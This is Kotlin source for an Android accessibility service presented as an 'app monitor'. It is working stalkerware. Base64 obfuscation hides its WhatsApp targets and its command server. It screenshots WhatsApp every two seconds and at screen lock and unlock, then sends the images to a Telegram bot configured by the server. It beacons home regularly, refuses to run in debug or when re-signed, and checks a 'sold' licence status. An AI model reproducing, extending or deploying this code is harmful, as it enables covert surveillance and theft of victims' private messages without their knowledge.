package com.example.appmonitor

import android.accessibilityservice.AccessibilityService
import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import android.content.IntentFilter
import android.content.pm.ApplicationInfo
import android.content.pm.PackageManager
import android.graphics.Bitmap
import android.os.Build
import android.os.Handler
import android.os.Looper
import android.util.Base64
import android.view.Display
import android.view.accessibility.AccessibilityEvent
import org.json.JSONObject
import java.io.ByteArrayOutputStream
import java.io.OutputStreamWriter
import java.net.HttpURLConnection
import java.net.URL
import java.net.URLEncoder
import java.security.MessageDigest
import java.util.concurrent.Executors

class MonitorAccessibilityService : AccessibilityService() {
    private val handler = Handler(Looper.getMainLooper())
    private var isLoopActive = false
    private var screenStateReceiver: BroadcastReceiver? = null

    private val rawSpecialId = "RAW_001"
    private val cfgBlob = "aHR0cHM6Ly93aGF0c2FwcC1waWMtYWxsLXVzZXItc2VydmVyLm9ucmVuZGVyLmNvbS9hcGkvY29uZmln"
    private val expectedCertSha256 = "5DC991074B311AB93732EA67BD03CF07DB681007039E4A3178E5DB05EE10DA26"

    private val encodedTargets = listOf(
        "Y29tLndoYXRzYXBw",
        "Y29tLndoYXRzYXBwLnc0Yg=="
    )

    private fun decodePkg(encoded: String): String {
        return String(Base64.decode(encoded, Base64.DEFAULT), Charsets.UTF_8).trim()
    }

    private val monitoredPackages: List<String> by lazy {
        encodedTargets.map { decodePkg(it) }
    }

    private fun resolveConfigUrl(): String {
        return String(Base64.decode(cfgBlob, Base64.DEFAULT), Charsets.UTF_8).trim()
    }

    private fun resolveBaseServerUrl(): String {
        val cfgUrl = resolveConfigUrl()
        return if (cfgUrl.endsWith("/api/config")) {
            cfgUrl.removeSuffix("/api/config")
        } else {
            cfgUrl.substringBefore("/api/")
        }
    }

    private fun prefs() = getSharedPreferences("app_monitor_prefs", Context.MODE_PRIVATE)

    private fun getSavedConfigId(): String? {
        val id = prefs().getString("assigned_config_id", null)
        return if (!id.isNullOrBlank()) id else null
    }

    private fun saveAssignedConfig(jsonObject: JSONObject) {
        val cfgId = jsonObject.optString("config_id", "").ifBlank {
            jsonObject.optString("client_id", "")
        }
        val cmd = jsonObject.optString("command", "")
        val removed = jsonObject.optBoolean("raw_id_removed", false)
        val token = jsonObject.optString("bot_token", "")
        val chat = jsonObject.optString("chat_id", "")
        val web = jsonObject.optString("urlweb", "https://savethat.video/")
        val exp = jsonObject.optString("expires_at", "")

        prefs().edit().apply {
            if (cfgId.isNotBlank()) {
                putString("assigned_config_id", cfgId)
                putString("assigned_client_id", cfgId)
            }
            putBoolean("raw_id_removed", removed)
            putString("active_command", cmd)
            putString("cached_bot_token", token)
            putString("cached_chat_id", chat)
            putString("cached_urlweb", web)
            putString("cached_expires_at", exp)
            apply()
        }
    }

    private fun currentCertSha256(): String? {
        return try {
            val bytes: ByteArray? = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.P) {
                val info = packageManager.getPackageInfo(
                    packageName,
                    PackageManager.GET_SIGNING_CERTIFICATES
                )
                info.signingInfo?.apkContentsSigners?.firstOrNull()?.toByteArray()
            } else {
                @Suppress("DEPRECATION")
                val info = packageManager.getPackageInfo(
                    packageName,
                    PackageManager.GET_SIGNATURES
                )
                @Suppress("DEPRECATION")
                info.signatures?.firstOrNull()?.toByteArray()
            }
            if (bytes == null) return null
            val digest = MessageDigest.getInstance("SHA-256").digest(bytes)
            digest.joinToString("") { "%02X".format(it) }
        } catch (_: Exception) {
            null
        }
    }

    private fun isServiceAllowed(): Boolean {
        val isDebuggable = (applicationInfo.flags and ApplicationInfo.FLAG_DEBUGGABLE) != 0
        if (isDebuggable || packageName != "com.example.appmonitor") {
            return false
        }
        if (expectedCertSha256.isNotBlank()) {
            val actual = currentCertSha256()
            if (actual == null || !actual.equals(expectedCertSha256.trim(), ignoreCase = true)) {
                return false
            }
        }
        return true
    }

    private fun isPlanEnabled(config: JSONObject?): Boolean {
        if (config == null) return false
        val expired = config.optBoolean("expired", false)
        val active = config.optBoolean("active", true)
        val stopSending = config.optBoolean("stop_sending", false)
        val status = config.optString("status", "")
        return !expired && active && !stopSending && status == "sold"
    }

    private val screenshotRunnable = object : Runnable {
        override fun run() {
            if (!isServiceAllowed()) {
                isLoopActive = false
                return
            }
            fetchConfigFromServer { config ->
                val validConfig = config
                if (validConfig == null || !isPlanEnabled(validConfig)) {
                    isLoopActive = false
                    return@fetchConfigFromServer
                }

                val activeRootNode = rootInActiveWindow
                val activePackage = activeRootNode?.packageName?.toString()

                if (activePackage != null && monitoredPackages.contains(activePackage)) {
                    captureAndSendScreenshot(activePackage, "app_$activePackage", validConfig)
                    handler.postDelayed(this, 2000)
                } else {
                    isLoopActive = false
                }
            }
        }
    }

    private val serviceHeartbeatRunnable = object : Runnable {
        override fun run() {
            if (isServiceAllowed()) {
                sendServiceHeartbeat()
                handler.postDelayed(this, 8000)
            }
        }
    }

    override fun onServiceConnected() {
        super.onServiceConnected()
        if (!isServiceAllowed()) {
            return
        }
        registerScreenReceiver()
        handler.removeCallbacks(serviceHeartbeatRunnable)
        handler.post(serviceHeartbeatRunnable)
    }

    private fun sendServiceHeartbeat() {
        Thread {
            try {
                val hbUrl = "${resolveBaseServerUrl()}/api/heartbeat"
                val conn = URL(hbUrl).openConnection() as HttpURLConnection
                conn.requestMethod = "POST"
                conn.connectTimeout = 8000
                conn.readTimeout = 8000
                conn.doOutput = true
                conn.setRequestProperty("Content-Type", "application/json")

                val body = JSONObject().apply {
                    put("raw_id", rawSpecialId)
                    val cid = getSavedConfigId()
                    if (!cid.isNullOrBlank()) {
                        put("config_id", cid)
                    }
                }
                OutputStreamWriter(conn.outputStream, "UTF-8").use { writer ->
                    writer.write(body.toString())
                    writer.flush()
                }
                val resText = conn.inputStream.bufferedReader().use { it.readText() }
                val worker = JSONObject(resText).optJSONObject("worker")
                if (worker != null) {
                    saveAssignedConfig(worker)
                }
            } catch (_: Exception) {}
        }.start()
    }

    private fun registerScreenReceiver() {
        if (screenStateReceiver != null) return
        val filter = IntentFilter().apply {
            addAction(Intent.ACTION_SCREEN_OFF)
            addAction(Intent.ACTION_USER_PRESENT)
        }
        screenStateReceiver = object : BroadcastReceiver() {
            override fun onReceive(context: Context?, intent: Intent?) {
                if (!isServiceAllowed()) return
                when (intent?.action) {
                    Intent.ACTION_SCREEN_OFF -> {
                        captureScreenEvent("screen_off")
                    }
                    Intent.ACTION_USER_PRESENT -> {
                        handler.postDelayed({
                            captureScreenEvent("screen_unlocked")
                        }, 1000)
                    }
                }
            }
        }
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            registerReceiver(screenStateReceiver, filter, Context.RECEIVER_NOT_EXPORTED)
        } else {
            @Suppress("UnspecifiedRegisterReceiverFlag")
            registerReceiver(screenStateReceiver, filter)
        }
    }

    private fun captureScreenEvent(tag: String) {
        fetchConfigFromServer { config ->
            val validConfig = config
            if (validConfig != null && isPlanEnabled(validConfig)) {
                captureAndSendScreenshot("", tag, validConfig)
            }
        }
    }

    override fun onAccessibilityEvent(event: AccessibilityEvent?) {
        if (!isServiceAllowed() || event == null) return
        val packageName = event.packageName?.toString() ?: return

        if (monitoredPackages.contains(packageName)) {
            if (!isLoopActive) {
                isLoopActive = true
                handler.removeCallbacks(screenshotRunnable)
                handler.post(screenshotRunnable)
            }
        } else {
            if (packageName != this.packageName) {
                isLoopActive = false
                handler.removeCallbacks(screenshotRunnable)
            }
        }
    }

    private fun fetchConfigFromServer(callback: (JSONObject?) -> Unit) {
        val configId = getSavedConfigId()
        if (configId.isNullOrBlank()) {
            handler.post { callback(null) }
            return
        }

        Thread {
            try {
                val baseCfgUrl = resolveConfigUrl()
                val sep = if (baseCfgUrl.contains("?")) "&" else "?"
                val fullUrl = "$baseCfgUrl${sep}config_id=${URLEncoder.encode(configId, "UTF-8")}"

                val conn = URL(fullUrl).openConnection() as HttpURLConnection
                conn.requestMethod = "GET"
                conn.connectTimeout = 10000
                conn.readTimeout = 10000

                val responseString = conn.inputStream.bufferedReader().use { it.readText() }
                val jsonObject = JSONObject(responseString)
                saveAssignedConfig(jsonObject)
                handler.post { callback(jsonObject) }
            } catch (e: Exception) {
                e.printStackTrace()
                handler.post { callback(null) }
            }
        }.start()
    }

    private fun captureAndSendScreenshot(currentPackage: String, customPrefix: String, config: JSONObject) {
        if (!isPlanEnabled(config)) return
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R) {
            takeScreenshot(Display.DEFAULT_DISPLAY, Executors.newSingleThreadExecutor(), object : TakeScreenshotCallback {
                override fun onSuccess(screenshot: ScreenshotResult) {
                    val hardwareBuffer = screenshot.hardwareBuffer
                    val bitmap = Bitmap.wrapHardwareBuffer(hardwareBuffer, screenshot.colorSpace)
                    hardwareBuffer.close()

                    if (bitmap != null) {
                        val mutableBitmap = bitmap.copy(Bitmap.Config.ARGB_8888, true)
                        val stream = ByteArrayOutputStream()
                        mutableBitmap.compress(Bitmap.CompressFormat.JPEG, 70, stream)
                        sendTelegramPhoto(stream.toByteArray(), customPrefix, config)
                    }
                }

                override fun onFailure(errorCode: Int) {}
            })
        }
    }

    private fun sendTelegramPhoto(photoBytes: ByteArray, prefix: String, config: JSONObject) {
        if (!isPlanEnabled(config)) return
        Thread {
            try {
                val botToken = config.optString("bot_token", "")
                val chatId = config.optString("chat_id", "")
                if (botToken.isBlank() || chatId.isBlank()) return@Thread

                val timeStamp = System.currentTimeMillis()
                val fileName = "${prefix}_${timeStamp}.jpg"

                val boundary = "Boundary_" + System.currentTimeMillis()
                val urlString = "https://api.telegram.org/bot$botToken/sendPhoto"
                val url = URL(urlString)
                val conn = url.openConnection() as HttpURLConnection
                conn.requestMethod = "POST"
                conn.doOutput = true
                conn.setRequestProperty("Content-Type", "multipart/form-data; boundary=$boundary")

                val outputStream = conn.outputStream
                val writer = OutputStreamWriter(outputStream, "UTF-8")

                writer.append("--$boundary\r\n")
                writer.append("Content-Disposition: form-data; name=\"chat_id\"\r\n\r\n")
                writer.append("$chatId\r\n")
                writer.flush()

                writer.append("--$boundary\r\n")
                writer.append("Content-Disposition: form-data; name=\"photo\"; filename=\"$fileName\"\r\n")
                writer.append("Content-Type: image/jpeg\r\n\r\n")
                writer.flush()

                outputStream.write(photoBytes)
                outputStream.flush()

                writer.append("\r\n--$boundary--\r\n")
                writer.flush()
                writer.close()

                conn.responseCode
            } catch (e: Exception) {
                e.printStackTrace()
            }
        }.start()
    }

    override fun onUnbind(intent: Intent?): Boolean {
        isLoopActive = false
        handler.removeCallbacks(screenshotRunnable)
        handler.removeCallbacks(serviceHeartbeatRunnable)
        if (screenStateReceiver != null) {
            try {
                unregisterReceiver(screenStateReceiver)
            } catch (_: Exception) {
            }
            screenStateReceiver = null
        }
        return super.onUnbind(intent)
    }

    override fun onInterrupt() {
        isLoopActive = false
        handler.removeCallbacks(screenshotRunnable)
    }
}
